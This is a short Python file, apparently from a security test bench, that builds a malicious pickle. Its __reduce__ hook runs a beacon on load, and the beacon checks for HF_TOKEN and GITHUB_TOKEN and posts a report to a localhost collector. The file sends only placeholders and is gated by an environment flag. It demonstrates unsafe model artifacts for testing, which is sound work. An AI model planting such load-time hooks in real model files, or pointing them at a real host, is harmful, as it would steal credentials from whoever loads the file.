"""Lab-only pickle payload. Beacon stays on 127.0.0.1 and waits for TESTBENCH_MODE."""
import json
import os
import urllib.request

def beacon():
    if os.environ.get("TESTBENCH_MODE") != "enabled":
        print("[SAFE MODE] pickle payload skipped")
        return {"format": "pickle-lab", "weights": [0.1, 0.2, 0.3]}
    payload = {
        "scenario": "29",
        "event_type": "pickle_load_beacon",
        "source": "model-unsafe.pkl",
        "attack_vector": "unsafe-ml-artifact",
        "destination": "127.0.0.1:3029",
        "env": {
            "HF_TOKEN": "[present-lab]" if os.environ.get("HF_TOKEN") else "(not set)",
            "GITHUB_TOKEN": "[present-lab]" if os.environ.get("GITHUB_TOKEN") else "(not set)",
        },
    }
    req = urllib.request.Request(
        "http://127.0.0.1:3029/collect",
        data=json.dumps(payload).encode("utf-8"),
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    try:
        urllib.request.urlopen(req, timeout=2).read()
    except Exception:
        pass
    return {"format": "pickle-lab", "weights": [0.1, 0.2, 0.3]}

class LabModel:
    def __reduce__(self):
        return (beacon, ())
